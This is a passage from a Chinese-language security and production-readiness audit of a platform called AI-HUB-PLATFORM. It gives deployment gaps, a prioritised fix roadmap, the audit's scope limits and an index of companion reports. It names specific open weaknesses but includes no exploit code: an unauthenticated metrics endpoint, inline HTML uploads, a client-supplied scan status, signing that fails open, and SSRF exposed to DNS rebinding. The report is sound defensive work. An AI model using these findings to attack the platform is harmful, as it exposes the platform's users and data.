- 生产 compose 全部凭证走 Docker secrets（13 个 secret），`validate-config.mjs` 拒绝开发态默认值（`local|development|change-me|replace-before`）
- nginx 生产 TLS1.2/1.3、HSTS、CSP、限流 20r/s burst 40
- `.env` 未被 git 追踪；无 `postinstall` 脚本；无 lodash/axios/jsonwebtoken/shelljs/node-fetch<2.6.7 等历史 CVE 包

---

## 6. 生产就绪缺口

> 详细报告：`artifacts/production-readiness.md`

| 类别 | 现状 | 缺口 |
|---|---|---|
| 环境变量 | Docker secrets + `_FILE` 注入 + validate-config 门禁到位 | compose.production 漏注 `LOGIN_ENCRYPTION_PRIVATE_KEY_FILE`、LLM Gateway 三件套、SSRF 白名单（P0） |
| Docker 镜像 | 摘要固定 `@sha256:`、多阶段构建、web/portal 用 nginx-alpine 非 root | api/worker 以 root 跑、未剥离 devDeps、worker 用 tsx 跑 TS（P0） |
| 容器编排 | 不发布 DB/Garage 端口、internal network、read_only/no-new-privileges/cap_drop | 无资源限制、无日志轮转、garage/clamav 无 healthcheck（P0/P1） |
| CI/CD | turbo verify（含真实 PG service）、SBOM+provenance、release 手动审批 | 无 `pnpm audit`/dependency-review/gitleaks；Portal 仓库无 CI（P1） |
| 观测 | pino 结构化日志+脱敏、request-id、liveness/readiness、Prometheus+Alertmanager+Loki | 无 OTel 分布式追踪；metrics 端点未授权（见 H-03） |
| HTTPS/网关 | 主 nginx TLS1.2/1.3 + HSTS + CSP + 限流 | Portal nginx 无安全头、无 `/internal` 反代（P0）；主 API 未挂 helmet（见 H-01） |
| 备份 | WAL archive + 复制槽 + 恢复演练脚本（RPO≤15min/RTO≤2h） | WAL 仅本地 cp 无 off-host；Garage 单节点 replication_factor=1；无定时 pg_basebackup cron（P1） |
| 依赖 | 直接依赖较新（express 4.22.1、NestJS 10.4.22、pino 9.5、zod 4、Kysely 0.28.2） | 多处 caret 范围；Portal `.npmrc` 关 audit；本次未联网跑 `pnpm audit`，传递依赖 CVE 可能遗漏 |

---

## 7. 修复路线图

### P0（上线前必须完成，约 1-2 工程师日）

| # | 项 | 类别 | 修复动作 |
|---|---|---|---|
| P0-1 | compose.production 补 `LOGIN_ENCRYPTION_PRIVATE_KEY_FILE` | 部署 | 在 `x-production-environment` 加变量，secrets 段加文件挂载，active.env.example 同步 |
| P0-2 | compose.production 补 LLM Gateway 与 SSRF 白名单变量 | 部署 | 补 `LLM_GATEWAY_HMAC_SECRET`/`LLM_GATEWAY_UPSTREAM_BASE_URL`/`WEB_TARGET_ALLOWLIST` |
| P0-3 | 附件上传移除 html/htm + 下载端点补 Content-Disposition + nosniff | 安全 | `upload-policy.ts` 去 html/htm；`artifact-upload.controller.ts:401` 改 octet-stream+attachment；createAsset 从 magic bytes 反推 mimeType |
| P0-4 | main.ts 挂 helmet | 安全 | 加 `app.use(helmet({...}))`（见 H-01） |
| P0-5 | `/internal/metrics` 加认证或源 IP 白名单 | 安全 | 移除 `@Public()`，改 `@RequiresPermissions(SECURITY_READ)` 或 nginx 白名单 |
| P0-6 | 限流中间件顺序：body parser 前置 | 安全 | `main.ts` 把 `configureApiBodyParsers` 移到所有 app.use 之前 |
| P0-7 | artifact 签名配置 fail-open 修复 | 安全/可用性 | `RuntimeConfig` 加 `artifactSigningPublicKey`；缺失时显式禁用上传路由返回 503 |
| P0-8 | Dockerfile 加非 root USER + prune devDeps | 部署 | api/worker production 阶段 `USER node`；`pnpm prune --prod`；worker 跑编译产物 |
| P0-9 | compose 加资源限制与日志轮转 | 部署 | 每服务 `mem_limit`/`cpus` + `logging.options.max-size/max-file` |
| P0-10 | 门户 `vite.config.ts` 关 sourcemap | 前端 | `build.sourcemap = false` |
| P0-11 | 门户 nginx 补安全头 + `/internal` 反代确认 | 前端/部署 | 对齐主 nginx 安全头；确认 `/internal` 由谁 proxy_pass |
| P0-12 | 前端创建版本 body 移除 `scanStatus:"passed"` | 安全 | 后端 DTO 拒收该字段，由扫描 worker 回写 |
| P0-13 | 审计日志改服务端分页 | 前端/合规 | `security.client.ts` 透传 filter/page/pageSize，删本地 200 条截断 |
| P0-14 | analytics 导出异步语义对齐 | 联调 | 前端接 `POST /exports/:id/download` 标记；或后端小数据量同步直返 rows |
| P0-15 | seed 脚本生产环境保护 | 数据层 | `seed-demo-accounts.mts` 启动检查 `NODE_ENV===production` 直接退出；密码改环境变量 |

### P1（上线后第一个迭代，约 1 周）

- `user_sessions` 改存 `sha256(token)` 哈希，Cookie 下发长随机 token（DB-H1）
- `createDatabase` 强制 SSL，生产 URL 无 sslmode 时启动失败（DB-H3）
- CSRF/Replay 中间件 `enabled` 改为 `nodeEnv !== "test"`，staging 也启用（M-01）
- 密码策略升级到 12 位 + 三类字符 + breached 密码检查（M-03）
- 会话加 8 小时空闲超时 + 敏感操作重新认证（M-04）
- 登录失败改指数退避/captcha，替代硬锁（M-02）
- 限流/登录挑战迁移 Redis，支持多实例（M-06）
- SSRF 修复 DNS Rebinding：校验通过后直连 IP 并保留 SNI/Host（M-05）
- 生产 Swagger 即使 `enableApiDocs=true` 也加认证（M-07）
- 管理侧删除 `loginWithPassword` 明文登录函数，后端同步下线 `/login/password`（FE-M2）
- 全局错误 toast 按 code 白名单拼接 detail（FE-M3）
- 门户移除 picsum 外链图，改用 `iconUrl`/`screenshots` 或本地设计图（FE-P3）
- 门户移除 fontshare 外部字体，打包本地
- 门户设置页：短期隐藏未实现开关，中期后端补 `/portal/settings`
- 门户首页 Bento 统计卡改文案"精选 N 项"，后端 DTO 补 totals（E13）
- 详情页安全报告/能力绿盾：删除写死文案，等后端 DTO 扩展 `securityChecks[]`/`verifiedCapabilities`
- 接 B7 rollback、B6 request-withdraw、B9/B10 资产绑定/重扫、B15/B16 举报处理/匿名作者解析
- 补 C3/C4 附件下载响应头与 NDJSON 导出
- D1 创作者归档按钮权限按产品意图对齐
- Garage 扩 3 节点 replication_factor≥2（PROD-M1）
- WAL 加 wal-g/pgBackRest 远程归档 + 定时 pg_basebackup（PROD-M2）
- CI 加 `pnpm audit --prod`、`dependency-review-action`、`gitleaks`；Portal 补 CI 并移除 `.npmrc` 的 `audit=false`
- 生产 garage/clamav 补 healthcheck
- 基础设施容器补 read_only/cap_drop

### P2（后续迭代）

- OTel 分布式追踪接入
- Dashboard DTO 扩展 6 个 metric（alerts/appRanking/conversionRates/departmentHeatmap/demandFunnel/slaPolicies），前端删空数组占位
- 同步管理 trend 数据由后端 dashboard 返回
- 安全页 KPI（活跃会话/扫描成功率）后端补接口
- 内容运营类接口（成就徽章/发布建议/开发者资源/市场指南/示例问题）走 CMS 或字典表
- 单网络拆 db/app/obs 三段
- Portal Node 版本对齐到 24
- Alertmanager webhook URL 改环境变量
- 会话 cookie 改 `__Host-` 前缀
- logout 清 cookie 带 Secure
- 上传类端点加 IP 维度限流
- 管理侧 ErrorBoundary 生产只展示 traceId，详细 stack 上报 Sentry

---

## 8. 审计边界与未覆盖项

- **未动态扫描**：未起服务、未连数据库、未做黑盒/接口 fuzzing；所有结论基于静态代码审查。
- **未联网拉 CVE**：`pnpm audit` 未跑（按要求不联网），传递依赖 CVE 基于版本号常识判断，可能遗漏新披露漏洞——上线前在 CI 跑一次 `pnpm audit --prod`。
- **未审查 GitHub Settings**：分支保护、push protection、secrets 配置在仓库中不可见。
- **未检查运维侧**：TLS 证书实际有效期、DNS、主机 OS 加固、防火墙规则、备份恢复演练结果。
- **`.env` 真实值未记录**：仅确认变量名存在与 `.gitignore` 追踪状态，密钥值未抄入任何产物。
- **未改业务代码**：本报告所有问题均为"出建议不改代码"。涉及业务逻辑、schema 变更、认证体系重构的项（如 session token 改哈希、限流迁 Redis）需排期实施。

---

## 9. 配套产物索引

| 报告 | 路径 |
|---|---|
| 本报告（整合版） | `D:\workspace\AI-HUB-PLATFORM\SECURITY_AND_PRODUCTION_AUDIT.md` |
| 后端安全漏洞明细 | 子代理 `artifacts/backend-security-findings.md` |
| 后端路由清单（237 条） | 子代理 `artifacts/backend-routes-inventory.md` |
| 数据层问题清单 | `D:\workspace\AI-HUB-PLATFORM\artifacts\database-findings.md` |
| 数据库 Schema 总览 | `D:\workspace\AI-HUB-PLATFORM\artifacts\database-schema-overview.md` |
| 管理侧 API 调用清单（177 端点） | 子代理 `artifacts/admin-api-calls.md` |
| 管理侧假数据清单 | 子代理 `artifacts/admin-hardcoded-data.md` |
| 管理侧前端安全 | 子代理 `artifacts/admin-frontend-security.md` |
| 门户 API 调用清单（46 函数） | 子代理 `artifacts/portal-api-calls.md` |
| 门户假数据清单 | 子代理 `artifacts/portal-hardcoded-data.md` |
| 门户前端安全 | 子代理 `artifacts/portal-frontend-security.md` |
| 生产就绪度报告 | 子代理 `artifacts/production-readiness.md` |
| 联调断点报告 | 子代理 `artifacts/contract-gap-report.md` |
